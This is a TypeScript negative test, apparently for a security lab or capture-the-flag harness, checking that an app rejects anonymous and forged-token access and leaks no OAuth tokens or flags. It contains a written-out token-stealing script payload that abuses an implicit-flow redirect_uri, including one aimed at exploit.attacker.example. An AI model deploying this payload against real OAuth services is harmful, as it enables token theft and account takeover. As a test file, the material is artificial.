import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const attack = (redirectUri: string) =>
  "<script>if(location.hash){fetch('/c?'+location.hash.slice(1))}else{location.href='https://id.sso.example/authorize?client_id=web&response_type=token&redirect_uri=" +
  encodeURIComponent(redirectUri) +
  "'}</script>";

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  for (const uri of [
    'https://exploit.attacker.example/exploit',
    'https://app.northwind.example/oauth/done',
  ]) {
    const res = await deliver(c, attack(uri));
    assert(!res.text.includes('access_token='), 'no token leaks via ' + uri);
  }
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
